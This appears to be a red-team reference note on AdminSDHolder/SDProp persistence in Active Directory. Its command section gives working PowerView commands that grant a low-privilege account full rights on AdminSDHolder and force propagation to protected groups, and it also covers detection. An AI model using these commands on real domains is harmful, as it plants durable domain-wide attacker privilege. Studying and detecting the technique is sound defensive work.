---
note_id: AD-6-08
title: "AdminSDHolder / SDProp persistence"
type: technique
phase: persist
mitre: [T1098]
impact_tier: tier-0
state_modifying: true
tools: [bloodhound, powerview]
canvas_node_id: 5938cf05f82c
tags: [active-directory, technique, phase/persist, mitre/T1098, tier-0, state-modifying]
aliases: ["AdminSDHolder / SDProp persistence"]
---

# AdminSDHolder / SDProp persistence

> [!warning] Operational Safety (State-Modifying)
> This technique modifies Active Directory state (ACLs, attributes, objects, or templates). Snapshot or record the original state before execution and restore it immediately after verification.

**MITRE:** `T1098`  |  **Phase:** `persist`  |  **Tools:** `bloodhound`, `powerview`
> **Detection:** Audit AdminSDHolder ACL changes and compare protected-account security descriptors before and after SDProp processing.

---

### Affected object / attribute
**`CN=AdminSDHolder,CN=System,DC=...`** — `nTSecurityDescriptor`.

### Concept (deep)
**SDProp** (every 60 minutes) copies the AdminSDHolder ACL to all **protected accounts and groups** (`adminCount=1`). Adding an ACE here is **quiet, durable persistence** across DA resets.

### Attack flow (Mermaid)
```mermaid
flowchart TD
    A[Write ACE on AdminSDHolder] --> B[SDProp runs every 60 min]
    B --> C[ACE propagates to Domain Admins / EA / protected groups]
    C --> D[Persistent domain-wide privilege]
```

### Commands
```bash
# ── Add GenericAll for lowpriv ───────────────────────────────────────
Add-ObjectAcl -TargetADSprefix 'CN=AdminSDHolder,CN=System,DC=corp,DC=local' \
  -PrincipalSamAccountName lowpriv -Rights All

# ── Force SDProp (optional) ──────────────────────────────────────────
Invoke-SDPropagator -timeoutMinutes 1

# ── Read the ACL (audit) ─────────────────────────────────────────────
impacket-dacledit -action read -target-dn 'CN=AdminSDHolder,CN=System,DC=corp,DC=local'
```

### Impact
**Persistent domain-wide privilege** on every protected account.

### Detection and defensive measures
**5136** on `CN=AdminSDHolder`; compare `adminCount=1` objects’ ACLs against baseline; alert on SDProp ACL drift.

---

## Connections
- **Parent MOC:** [[06 - Domain Persistence & Dominance]]
- **Upstream / Prerequisites:** [[M5 - Multi-Host - DC Access]] *(SDProp)*
- **Downstream / Next Steps:** [[Golden certificate (CA key theft)]] *(CA access)*
- **Tools Used:** [[BloodHound]], [[PowerSploit]]
- **Visual Map:** [[AD.canvas]]
